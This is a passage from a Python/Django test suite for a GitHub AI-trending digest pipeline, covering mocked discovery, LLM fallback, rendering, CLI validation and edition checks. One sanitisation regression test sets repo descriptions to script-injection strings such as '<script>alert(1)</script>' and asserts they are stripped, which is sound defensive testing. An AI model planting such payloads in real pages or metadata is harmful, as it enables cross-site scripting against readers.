                    r.latest_release_published_at = "2026-12-05T12:00:00Z"
                    r.release_fetch_status = "ok"
                    r.readme_excerpt = (
                        "Full architecture and benchmarks for agent evals."
                    )
                    r.readme_fetch_status = "ok"
                    r.quick_try_commands = ["pip install repo-14"]
            return rs

        with (
            patch("blog.github_roundup.discover_repositories", return_value=cands),
            patch("blog.github_roundup.discover_watchlist_releases", return_value=[]),
            patch("blog.github_roundup.enrich_repositories", side_effect=fake_enrich),
        ):
            res = run_github_roundup_pipeline(
                digest_date="2026-12-06",
                max_items=3,
                use_jev=False,
                use_llm=False,
                dry_run=True,
            )

        self.assertEqual(res["status"], "dry_run")
        # Replacements repo-12, repo-13, repo-14 were enriched after memory filtering!
        for k in ("org/repo-12", "org/repo-13", "org/repo-14"):
            self.assertIn(k, enriched_calls)
        self.assertEqual(res["selected_repos"][0]["full_name"], "org/repo-12")

    def test_malformed_openai_synthesis_falls_back_cleanly_and_records_degradation(
        self,
    ):
        p_disc, p_wl, p_enr = self._mock_pipeline_calls()
        bad_llm_resp = {
            "choices": [
                {
                    "message": {
                        "content": json.dumps(
                            {
                                "title": "Bad",
                                "lede": "x",
                                "tags": [],
                                "top_stories": [],
                                "sections": [],
                                "through_line": "x",
                            }
                        )
                    }
                }
            ]
        }
        with (
            p_disc,
            p_wl,
            p_enr,
            patch(
                "blog.github_roundup._http_post_json_with_backoff",
                return_value=bad_llm_resp,
            ),
            patch.dict(os.environ, {"OPENAI_API_KEY": "sk-test"}, clear=False),
        ):
            res = run_github_roundup_pipeline(
                digest_date="2026-12-06",
                max_items=4,
                use_jev=False,
                use_llm=True,
                dry_run=True,
            )

        self.assertEqual(res["status"], "dry_run")
        self.assertFalse(res["llm_used"])
        self.assertTrue(res["fallback_mode"])
        self.assertTrue(res["fallback_reason"])
        self.assertTrue(any("fallback" in w.lower() for w in res["warnings"]))
        # Dry-run validated the exact normalized payload contract
        self.assertIn("normalized_payload", res)
        self.assertEqual(res["normalized_payload"]["schema_version"], 2)

    def test_github_decision_card_template_legacy_edition_and_unchanged_morning_digest(
        self,
    ):
        gh_series = ensure_github_series()
        gh_series.auto_publish = True
        gh_series.save(update_fields=["auto_publish"])

        p_disc, p_wl, p_enr = self._mock_pipeline_calls()
        with p_disc, p_wl, p_enr:
            res = run_github_roundup_pipeline(
                digest_date="2026-12-06",
                max_items=4,
                use_jev=False,
                use_llm=False,
            )

        gh_digest = Digest.objects.get(pk=res["digest_id"])
        publish_digest(gh_digest)
        gh_resp = self.client.get(gh_digest.get_absolute_url())
        self.assertEqual(gh_resp.status_code, 200)
        # GitHub-only root class and decision card markup
        self.assertContains(gh_resp, 'class="dg-magazine dg-github-weekly"')
        self.assertContains(gh_resp, "dg-gh-card")
        self.assertContains(gh_resp, "dg-gh-pills")
        self.assertContains(gh_resp, "License: Permissive \u00b7 MIT")
        self.assertContains(gh_resp, "What changed")
        self.assertContains(gh_resp, "Stack fit")
        self.assertContains(gh_resp, "Adopt / skip")
        self.assertContains(gh_resp, "Quick try (from README)")
        self.assertContains(gh_resp, "uv tool install agent-orchestrator")
        self.assertNotContains(gh_resp, "Average Stars/Day Since Creation")
        self.assertContains(gh_resp, "The Big Shift")
        self.assertContains(gh_resp, "Early signals")
        self.assertContains(gh_resp, "On My Radar")
        self.assertContains(gh_resp, "Repo &nearr;")
        self.assertContains(gh_resp, "5 repos scanned")
        self.assertNotContains(gh_resp, "Also in this morning")
        self.assertNotContains(gh_resp, "newsletters triaged")
        # Markdown also includes repo_meta dossier
        self.assertIn("**What changed:**", gh_digest.body_md)
        self.assertIn("uv tool install agent-orchestrator", gh_digest.body_md)

        # Legacy GitHub Weekly edition WITHOUT repo_meta still renders normally
        legacy_gh, _ = submit_digest(
            series=gh_series,
            title="GitHub AI Trending — November 1, 2026",
            digest_date="2026-11-01",
            edition_headline="Legacy Edition",
            edition_number=1,
            lede="Legacy lede without repo_meta.",
            sections=[
                {
                    "heading": "Agents & Workflows",
                    "items": [
                        {
                            "title": "legacy/repo",
                            "url": "https://github.com/legacy/repo",
                            "summary": "Legacy summary paragraph.",
                        }
                    ],
                }
            ],
        )
        legacy_resp = self.client.get(legacy_gh.get_absolute_url())
        self.assertEqual(legacy_resp.status_code, 200)
        self.assertNotContains(legacy_resp, "dg-gh-card")

        # Morning Digest remains 100% untouched (no dg-github-weekly, no dg-gh-card, no repo_meta)
        md_series, _ = Series.objects.get_or_create(
            slug=DEFAULT_SERIES_SLUG,
            defaults={"name": "Morning Digest", "auto_publish": True},
        )
        md_digest, _ = submit_digest(
            series=md_series,
            title="Morning Digest — December 6, 2026",
            digest_date="2026-12-06",
            edition_headline="Chip Costs Drop as Grid Demand Rises",
            edition_number=42,
            lede="Inference pricing and grid capacity collided this morning.",
            sections=[
                {
                    "heading": "AI",
                    "dek": "Inference shifts.",
                    "items": [
                        {
                            "title": "New Inference Engine Cuts Latency",
                            "url": "https://example.com/inference",
                            "summary": "Latency fell by 40 percent in production benchmarks.",
                            "depth": "brief",
                        }
                    ],
                }
            ],
            also_in_inbox=[
                {
                    "sender": "Stratechery",
                    "title": "Cloud Margins Revisited",
                    "url": "https://example.com/stratechery",
                }
            ],
            meta={"triaged_count": 18},
        )
        publish_digest(md_digest)
        self.assertNotIn("repo_meta", md_digest.payload_json["sections"][0]["items"][0])

        md_resp = self.client.get(md_digest.get_absolute_url())
        self.assertEqual(md_resp.status_code, 200)
        self.assertContains(md_resp, '<article class="dg-magazine">')
        self.assertNotContains(md_resp, "dg-github-weekly")
        self.assertNotContains(md_resp, "dg-gh-card")
        self.assertContains(md_resp, "Also on the desk")
        self.assertContains(md_resp, "Also in this morning&rsquo;s inbox")
        self.assertContains(md_resp, "Read &nearr;")
        self.assertContains(md_resp, "18 newsletters triaged")

        # Verify scoped CSS rules for 375px overflow safety
        css_path = (
            Path(__file__).resolve().parent / "static" / "blog" / "digest_motion.css"
        )
        css_text = css_path.read_text(encoding="utf-8")
        self.assertIn(".dg-github-weekly .dg-gh-pills", css_text)
        self.assertIn("overflow-wrap: anywhere;", css_text)
        self.assertIn("overflow-x: auto;", css_text)

    def test_management_command_validation_scheduler_require_edition_and_db_write(self):
        # 1. Invalid CLI inputs fail BEFORE any network calls
        with patch("blog.github_roundup.urlopen") as mock_net:
            for bad_args in (
                ["--days", "0"],
                ["--days", "31"],
                ["--max-items", "-1"],
                ["--max-items", "50"],
                ["--min-stars", "-5"],
                ["--min-signal", "1.5"],
                ["--min-signal", "nan"],
                ["--date", "not-a-date"],
            ):
                with self.assertRaises(CommandError, msg=f"Should reject {bad_args}"):
                    call_command("generate_github_roundup", *bad_args)
            mock_net.assert_not_called()

        # 2. --require-token fails before network calls when GITHUB_TOKEN is unset
        with (
            patch.dict(os.environ, {"GITHUB_TOKEN": ""}, clear=False),
            patch("blog.github_roundup.urlopen") as mock_net,
        ):
            with self.assertRaises(CommandError):
                call_command("generate_github_roundup", "--require-token")
            mock_net.assert_not_called()

        # 3. --require-edition exits nonzero when empty / filtered_all
        p_disc_e, p_wl_e, p_enr_e = self._mock_pipeline_calls(cands=[])
        with p_disc_e, p_wl_e, p_enr_e:
            with self.assertRaises(CommandError):
                call_command(
                    "generate_github_roundup",
                    "--date",
                    "2026-12-06",
                    "--require-edition",
                    "--skip-jev",
                    "--no-llm",
                )

        # 4. --dry-run prints validated JSON and creates zero DB objects
        p_disc, p_wl, p_enr = self._mock_pipeline_calls()
        dry_out = io.StringIO()
        with p_disc, p_wl, p_enr:
            call_command(
                "generate_github_roundup",
                "--days",
                "7",
                "--max-items",
                "4",
                "--min-stars",
                "50",
                "--min-signal",
                "0.60",
                "--skip-jev",
                "--no-llm",
                "--date",
                "2026-12-06",
                "--dry-run",
                stdout=dry_out,
            )

        parsed = json.loads(dry_out.getvalue())
        self.assertEqual(parsed["status"], "dry_run")
        self.assertEqual(parsed["series"], GITHUB_SERIES_SLUG)
        self.assertEqual(parsed["selected"], 4)
        self.assertFalse(Series.objects.filter(slug=GITHUB_SERIES_SLUG).exists())
        self.assertFalse(Digest.objects.exists())

        # 5. Normal run with --require-edition writes Digest & Series cleanly
        p_disc2, p_wl2, p_enr2 = self._mock_pipeline_calls()
        run_out = io.StringIO()
        with p_disc2, p_wl2, p_enr2:
            call_command(
                "generate_github_roundup",
                "--days",
                "7",
                "--max-items",
                "4",
                "--skip-jev",
                "--no-llm",
                "--date",
                "2026-12-06",
                "--require-edition",
                stdout=run_out,
            )

        output = run_out.getvalue()
        self.assertIn("GitHub AI Trending created", output)
        self.assertIn("acme/agent-orchestrator", output)
        self.assertIn("Headline:", output)
        self.assertTrue(Series.objects.filter(slug=GITHUB_SERIES_SLUG).exists())
        self.assertEqual(
            Digest.objects.filter(series__slug=GITHUB_SERIES_SLUG).count(), 1
        )

    def test_hostile_repo_descriptions_and_tags_survive_full_submission_without_intake_error(
        self,
    ):
        # B2 regression: hostile HTML/style in descriptions, release tags, and runner-ups
        cands = _sample_candidates(2026, 12, 6)
        first_cand = cands[0]
        runner_cand = cands[4]
        first_cand.description = (
            "Parses <script>alert(1)</script> and <style>body{}</style> with "
            '<div style="color:red">blocks</div> and style=color:red.'
        )
        first_cand.latest_release_tag = "<b>v1.0</b>"
        first_cand.latest_release_body = (
            "Fixes <script>xss</script> and <table style=width:100%> rendering."
        )
        runner_cand.description = (
            "Runner-up parsing <script> and <style> blocks with style=color:red"
        )

        # 1. Deterministic fallback path -> full DB submission succeeds cleanly
        p_disc, p_wl, p_enr = self._mock_pipeline_calls(cands)
        with p_disc, p_wl, p_enr:
            res_fb = run_github_roundup_pipeline(
                digest_date="2026-12-06",
                max_items=4,
                use_jev=False,
                use_llm=False,
            )
        self.assertEqual(res_fb["status"], "submitted")
        self.assertEqual(res_fb["selected"], 4)
        self.assertEqual(res_fb["runner_ups"], 1)
        fb_digest = Digest.objects.get(pk=res_fb["digest_id"])
        self.assertNotIn("<script", fb_digest.body_md.lower())
        self.assertNotIn("<style", fb_digest.body_md.lower())
        self.assertNotIn("style=", fb_digest.body_md.lower())
        self.assertIn("v1.0", fb_digest.body_md)

        # 2. LLM synthesis path with same hostile repo metadata -> also succeeds cleanly
        Digest.objects.all().delete()
        cands_llm = _sample_candidates(2026, 12, 13)
        first_llm = cands_llm[0]
        runner_llm = cands_llm[4]
        first_llm.description = (
            'Parses <script> and <style> with <div style="color:red">x</div>'
        )
        first_llm.latest_release_tag = "<b>v1.0</b>"
        runner_llm.description = (
            "Runner-up with <script> and <style> blocks style=color:red"
        )
        llm_sections = [
            {
                "heading": "Agents & MCP",
                "dek": "Agent runtimes.",
                "items": [
                    {
                        "repo_key": "acme/agent-orchestrator",
                        "title": "acme/agent-orchestrator",
                        "dek": "Deterministic MCP runner.",
                        "paragraphs": [
                            "Safe LLM prose covering Option<String> handling."
                        ],
                        "what_changed": "Shipped release v1.0.",
                        "adopt_when": "Adopt for MCP sandboxing.",
                        "skip_caveat": "Requires Python 3.11+.",
                        "incumbent_comparison": "",
                        "pull_quote": {"text": "", "attribution": ""},
                        "why_it_matters": "Improves replayability.",
                        "deep_dive": "Detailed architecture overview.",
                    }
                ],
            },
            {
                "heading": "Inference & Model Systems",
                "dek": "Inference engines.",
                "items": [
                    {
                        "repo_key": "fastml/tiny-vllm",
                        "title": "fastml/tiny-vllm",
                        "dek": "Quantized Rust inference.",
                        "paragraphs": ["Runs Vec<u8> quantized tensors cleanly."],
                        "what_changed": "Shipped v0.4.0.",
                        "adopt_when": "Adopt for local CUDA serving.",
                        "skip_caveat": "Requires CUDA 12.1.",
                        "incumbent_comparison": "",
                        "pull_quote": {"text": "", "attribution": ""},
                        "why_it_matters": "Smaller deployment footprint.",
                        "deep_dive": "Kernel details.",
                    }
                ],
            },
            {
                "heading": "Evals, Retrieval & Data",
                "dek": "Eval harnesses.",
                "items": [
                    {
                        "repo_key": "evalhq/bench-harness",
                        "title": "evalhq/bench-harness",
                        "dek": "",
                        "paragraphs": ["Reproducible trajectory grading."],
                        "what_changed": "Initial public release.",
                        "adopt_when": "Adopt for prompt regression checks.",
                        "skip_caveat": "Young repository.",
                        "incumbent_comparison": "",
                        "pull_quote": {"text": "", "attribution": ""},
                        "why_it_matters": "Catches eval drift.",
                        "deep_dive": "",
                    }
                ],
            },
            {
                "heading": "AI Engineering Infrastructure",
                "dek": "Sandboxes.",
                "items": [
                    {
                        "repo_key": "syslab/microbox",
                        "title": "syslab/microbox",
                        "dek": "",
                        "paragraphs": ["MicroVM execution sandbox for agents."],
                        "what_changed": "Published Go CLI.",
                        "adopt_when": "Adopt for untrusted code execution.",
                        "skip_caveat": "Linux host required.",
                        "incumbent_comparison": "",
                        "pull_quote": {"text": "", "attribution": ""},
                        "why_it_matters": "Isolates agent commands.",
                        "deep_dive": "",
                    }
                ],
            },
        ]
        fake_llm = {
            "choices": [
                {
                    "message": {
                        "content": json.dumps(
                            {
                                "title": "Agent Sandboxes and Quantized Runtimes Lead",
                                "lede": "Four verified repos shipped this week.",
                                "tags": ["github", "open-source", "agents", "rust"],
                                "top_stories": [],
                                "sections": llm_sections,
                                "through_line": "Systems safety and local inference lead.",
                            }
                        )
                    }
                }
            ]
        }
        p_disc2, p_wl2, p_enr2 = self._mock_pipeline_calls(cands_llm)
        with (
            p_disc2,
            p_wl2,
            p_enr2,
            patch(
                "blog.github_roundup._http_post_json_with_backoff",
                return_value=fake_llm,
            ),
            patch.dict(os.environ, {"OPENAI_API_KEY": "sk-test"}, clear=False),
        ):
            res_llm = run_github_roundup_pipeline(
                digest_date="2026-12-13",
                max_items=4,
                use_jev=False,
                use_llm=True,
            )
        self.assertEqual(res_llm["status"], "submitted")
        self.assertTrue(res_llm["llm_used"])
        self.assertFalse(res_llm["fallback_mode"])

        # 3. Management command wraps unexpected IntakeError cleanly into CommandError
        with patch(
            "blog.management.commands.generate_github_roundup.run_github_roundup_pipeline",
            side_effect=IntakeError("unexpected intake failure"),
        ):
            with self.assertRaises(CommandError) as ctx:
                call_command("generate_github_roundup", "--date", "2026-12-13")
        self.assertIn("unexpected intake failure", str(ctx.exception))

        # Direct _plain_text sanity check
        self.assertEqual(_plain_text("<b>v1.0</b>"), "v1.0")
        self.assertNotIn("style=", _plain_text("a style=color:red b"))

    def test_minimum_enrichment_excludes_rate_limited_and_failed_root_repos(self):
        # B3 regression: enrichment_attempted alone must NOT admit failed/rate-limited repos
        good = _sample_candidates(2026, 12, 6)[0]
        good.enriched = False
        good.enrichment_attempted = False
        good.root_fetch_status = "skipped"

        rate_limited = _sample_candidates(2026, 12, 6)[1]
        rate_limited.enriched = False
        rate_limited.enrichment_attempted = False
        rate_limited.root_fetch_status = "skipped"

        root_failed = _sample_candidates(2026, 12, 6)[2]
        root_failed.enriched = False
        root_failed.enrichment_attempted = False
        root_failed.root_fetch_status = "skipped"

        def fake_enrich(rs, **kw):
            for r in rs:
                r.enrichment_attempted = True
                if r.canonical_key == good.canonical_key:
                    r.enriched = True
                    r.root_fetch_status = "ok"
                    r.readme_fetch_status = "ok"
                    r.release_fetch_status = "ok"
                elif r.canonical_key == rate_limited.canonical_key:
                    # Rate limit hit on first fetch: attempted=True, enriched=False
                    r.enriched = False
                    r.release_fetch_status = "failed"
                    r.readme_fetch_status = "skipped"
                    r.root_fetch_status = "skipped"
                elif r.canonical_key == root_failed.canonical_key:
                    # Root listing failed even though other fetches ran
                    r.enriched = True
                    r.release_fetch_status = "ok"
                    r.readme_fetch_status = "ok"
                    r.root_fetch_status = "failed"
            return rs

        with (
            patch(
                "blog.github_roundup.discover_repositories",
                return_value=[good, rate_limited, root_failed],
            ),
            patch("blog.github_roundup.discover_watchlist_releases", return_value=[]),
            patch("blog.github_roundup.enrich_repositories", side_effect=fake_enrich),
        ):
            res = run_github_roundup_pipeline(
                digest_date="2026-12-06",
                max_items=5,
                use_jev=False,
                use_llm=False,
                dry_run=True,
            )

        self.assertEqual(res["status"], "dry_run")
        selected_names = [row["full_name"] for row in res["selected_repos"]]
        self.assertEqual(selected_names, [good.full_name])

    def test_verify_edition_allows_manually_published_when_auto_publish_false_and_dag_passes_date_arg(
        self,
    ):
        series = ensure_github_series()
        series.auto_publish = False
        series.save(update_fields=["auto_publish"])

        p_disc, p_wl, p_enr = self._mock_pipeline_calls(_sample_candidates(2026, 12, 6))
        with p_disc, p_wl, p_enr:
            res = run_github_roundup_pipeline(
                digest_date="2026-12-06",
                max_items=4,
                use_jev=False,
                use_llm=False,
            )
        digest = Digest.objects.get(pk=res["digest_id"])
        self.assertEqual(digest.status, Digest.STATUS_DRAFT)

        # Draft passes when auto_publish=False
        info_draft = verify_github_roundup_edition("2026-12-06")
        self.assertEqual(info_draft["status"], Digest.STATUS_DRAFT)

        # Manually publishing the draft must STILL pass verification when auto_publish=False
        publish_digest(digest)
        digest.refresh_from_db()
        self.assertEqual(digest.status, Digest.STATUS_PUBLISHED)
        info_pub = verify_github_roundup_edition("2026-12-06")
        self.assertEqual(info_pub["status"], Digest.STATUS_PUBLISHED)

        # When auto_publish=True, draft still fails while published passes
        series.auto_publish = True
        series.save(update_fields=["auto_publish"])
        self.assertEqual(
            verify_github_roundup_edition("2026-12-06")["status"],
            Digest.STATUS_PUBLISHED,
        )
        digest.status = Digest.STATUS_DRAFT
        digest.save(update_fields=["status"])
        with self.assertRaises(GitHubRoundupError):
            verify_github_roundup_edition("2026-12-06")

        # Verify Dagu YAML passes "${DATE}" explicitly instead of reading os.environ.get('DATE')
        dag_path = (
            Path(__file__).resolve().parent.parent
            / "dags"
            / "github-weekly-roundup.yaml"
        )
        dag_text = dag_path.read_text(encoding="utf-8")
        self.assertIn('"${DATE}"', dag_text)
        self.assertNotIn("os.environ.get('DATE'", dag_text)
